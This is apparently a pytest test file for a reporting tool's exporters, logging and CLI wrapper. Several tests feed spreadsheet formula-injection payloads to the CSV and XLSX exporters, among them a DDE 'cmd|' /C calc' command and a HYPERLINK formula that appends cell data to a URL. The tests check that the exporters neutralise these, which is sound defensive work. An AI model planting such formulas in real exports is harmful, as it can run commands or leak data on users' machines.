"""Downloads, the run log and the CLI's log file."""

import csv
import io
import json
import logging
import os
import signal
import sys
import threading
import time
from decimal import Decimal

import openpyxl
import pandas as pd
import pytest

from yamlboard import cli, export, logs
from yamlboard import query as q
from yamlboard.engine import DB_ERRORS, engine_for, run


def test_formats():
    assert export.formats([]) == ["CSV", "JSON", "XLSX", "HTML"]
    assert export.formats(["json", "Excel"]) == ["JSON", "XLSX"]
    assert export.formats(["CSV", "PDF"]) == ["CSV"]          # not a format yamlboard writes


def test_xlsx_keeps_types_and_writes_utc():
    df = pd.DataFrame({
        "at": pd.to_datetime(["2026-03-01 10:00"]).tz_localize("UTC"),
        "region": ["north"], "amount": [Decimal("12.50")], "n": [3],
    })
    back = pd.read_excel(io.BytesIO(export.render(df, "XLSX", sheet="detail")), sheet_name="detail")
    assert back.to_dict("records") == [
        {"at": pd.Timestamp("2026-03-01 10:00"), "region": "north", "amount": 12.5, "n": 3}]


def test_csv_and_json_are_iso_utc():
    df = pd.DataFrame({"at": pd.to_datetime(["2026-03-01 10:00"]).tz_localize("UTC")})
    assert "2026-03-01T10:00:00Z" in export.render(df, "CSV")
    assert "2026-03-01T10:00:00Z" in export.render(df, "JSON")


LINK = '=HYPERLINK("http://example.com/?"&A3,"click")'


def test_xlsx_writes_no_formula():
    df = pd.DataFrame({"=1+1": [LINK, "+1+1", "plain", None], "n": [-1, 2, 3, 4]})
    sheet = openpyxl.load_workbook(io.BytesIO(export.render(df, "XLSX")))["data"]
    assert "f" not in [c.data_type for row in sheet.iter_rows() for c in row]
    assert (sheet["A1"].value, sheet["A2"].value, sheet["B2"].value) == ("=1+1", LINK, -1)  # nothing is added
    assert sheet["A2"].quotePrefix


@pytest.mark.parametrize("text", [LINK, "+1+1", "-1+cmd|' /C calc'!A0", "@SUM(1)", "\t=1", "\r=1", "\n=1", "＝1+1",
                                  "-2,5+cmd"])
def test_csv_puts_an_apostrophe_before_a_formula(text):
    df = pd.DataFrame({"note": [text]})
    for col in (df["note"], df["note"].astype("category"), df["note"].astype("string")):
        back = next(iter(list(csv.reader(io.StringIO(export.render(col.to_frame(), "CSV"), newline="")))[1:]))
        assert back[0][0] == "'"
        assert back[0].replace("'", "").replace("\r", "\n") == text.replace("'", "").replace("\r", "\n")
    assert json.loads(export.render(df, "JSON")) == [{"note": text}]  # no spreadsheet runs JSON


def test_a_carriage_return_does_not_cut_a_csv_row():
    df = pd.DataFrame({"a\rb": ["one\rtwo", "one\r\ntwo"], "n": [1, 2]})
    rows = list(csv.reader(io.StringIO(export.render(df, "CSV"), newline="")))
    assert [len(r) for r in rows] == [2, 2, 2] and [r[1] for r in rows] == ["n", "1", "2"]


@pytest.mark.parametrize("text, safe", [
    ("x;=1+1", "x;'=1+1"), ('x;"=1+1"', "x;\"'=1+1\""), ("a\n=1+1", "a\n'=1+1"), ("a\t-1+cmd|' /C calc'!A0", None),
    ("x;@SUM(1)", "x;'@SUM(1)"), ("to do:\n- call\n- write; -5", "to do:\n- call\n- write; -5"), ("a;b=c", "a;b=c"),
    ("to do:\n- call Bob (urgent)\n- done!", "to do:\n- call Bob (urgent)\n- done!"),
    ("Title\n=====\nbody", "Title\n=====\nbody"), ("a\n==1+1", "a\n'==1+1"),
    ("Thanks\n-- Bob (sales)\n@bob (hi)", "Thanks\n-- Bob (sales)\n@bob (hi)")])
def test_csv_where_a_spreadsheet_splits_a_text(text, safe):
    """Excel splits on `;` where the comma is the decimal mark, and does not see the quotes of a cell cut that way."""
    assert export.csv_text(text) == (safe or "a\t'-1+cmd|' /C calc'!A0")


def test_csv_leaves_numbers_and_plain_text():
    texts = ["-12.50", "+33 6 12 34 56 78", "-3%", "-1e5", "-", "a=b", "", "2026-03-01"]
    df = pd.DataFrame({"t": texts, "n": range(-4, 4), "d": [Decimal("-1.5")] * 8})
    assert export.render(df, "CSV") == df.to_csv(index=False)
    assert "'=x" in export.render(pd.DataFrame({"=x": [1]}), "CSV")


def test_each_run_is_logged_with_its_id_and_sql(caplog):
    engine = engine_for("duckdb:///:memory:")
    with caplog.at_level(logging.INFO, logger="yamlboard"):
        df = run(engine, q.Statement("SELECT :x AS x", {"x": 7}))
    run_id = df.attrs["run_id"]
    start, done = [r.getMessage() for r in caplog.records if run_id in r.getMessage()]
    assert "SELECT :x AS x" in start and "{'x': 7}" in start
    assert done.endswith(" s") and ": 1 rows in" in done


def test_a_failed_run_is_logged(caplog):
    engine = engine_for("duckdb:///:memory:")
    with caplog.at_level(logging.INFO, logger="yamlboard"), pytest.raises(DB_ERRORS):  # pandas 3 wraps the error, pandas 2 does not
        run(engine, q.Statement("SELECT nope", {}))
    assert any(r.levelno == logging.WARNING and "failed" in r.getMessage() for r in caplog.records)


def test_log_dir_option_creates_the_directory(monkeypatch, tmp_path):
    seen = {}
    monkeypatch.setattr(cli, "_call", lambda cmd, env: seen.update(env) or 0)
    assert cli.main(["dev", "--log-dir", str(tmp_path / "runs")]) == 0
    assert seen["YAMLBOARD_LOG_DIR"] == str(tmp_path / "runs")
    assert (tmp_path / "runs" / "yamlboard-dev.log").exists()


def test_default_log_dir_is_logs_here(monkeypatch, tmp_path):
    monkeypatch.delenv("YAMLBOARD_LOG_DIR")
    monkeypatch.chdir(tmp_path)
    assert logs.log_dir() == tmp_path / "logs"


@pytest.mark.skipif(sys.platform == "win32" or os.geteuid() == 0,
                    reason="POSIX permissions (mkdir mode); root writes anywhere")
def test_app_does_not_start_without_a_writable_log_dir(monkeypatch, tmp_path, capsys):
    started = []
    monkeypatch.setattr(cli, "_call", lambda cmd, env: started.append(cmd) or 0)
    locked = tmp_path / "locked"
    locked.mkdir(mode=0o500)
    assert cli.main(["run", "examples/reports", "--log-dir", str(locked)]) == 2
    assert cli.main(["run", "examples/reports", "--log-dir", str(locked / "sub")]) == 2
    (tmp_path / "file").write_text("")
    assert cli.main(["run", "examples/reports", "--log-dir", str(tmp_path / "file")]) == 2
    assert not started
    err = capsys.readouterr().err
    assert "no write permission" in err and "cannot create" in err and "not starting" in err


def test_theme_is_a_default(monkeypatch, tmp_path):
    seen = {}
    monkeypatch.setattr(cli, "_call", lambda cmd, env: seen.update(env) or 0)
    cli.main(["dev", "--log-dir", str(tmp_path)])
    assert seen["STREAMLIT_THEME_PRIMARY_COLOR"] == "#174D98"
    monkeypatch.setenv("STREAMLIT_THEME_PRIMARY_COLOR", "#000000")
    cli.main(["dev", "--log-dir", str(tmp_path)])
    assert seen["STREAMLIT_THEME_PRIMARY_COLOR"] == "#000000"


def test_json_writes_postgres_numeric_as_numbers():
    df = pd.DataFrame({"amount": [Decimal("1.5"), None], "name": ["a", "b"]})
    assert export.render(df, "JSON") == '[{"amount":1.5,"name":"a"},{"amount":null,"name":"b"}]'


@pytest.mark.skipif(sys.platform == "win32", reason="POSIX signals: os.kill ends the process on Windows")
def test_ctrl_c_and_kill_15_stop_streamlit_not_the_wrapper():
    """Ctrl+C reaches the child itself, so the wrapper ignores it; kill -15 is passed on to the child."""
    def signal_me():
        time.sleep(0.5)
        os.kill(os.getpid(), signal.SIGINT)  # no KeyboardInterrupt in the wrapper
        time.sleep(0.2)
        os.kill(os.getpid(), signal.SIGTERM)

    before = signal.getsignal(signal.SIGINT)
    threading.Thread(target=signal_me).start()
    assert cli._call([sys.executable, "-c", "import time; time.sleep(30)"], dict(os.environ)) == 128 + 15
    assert signal.getsignal(signal.SIGINT) is before
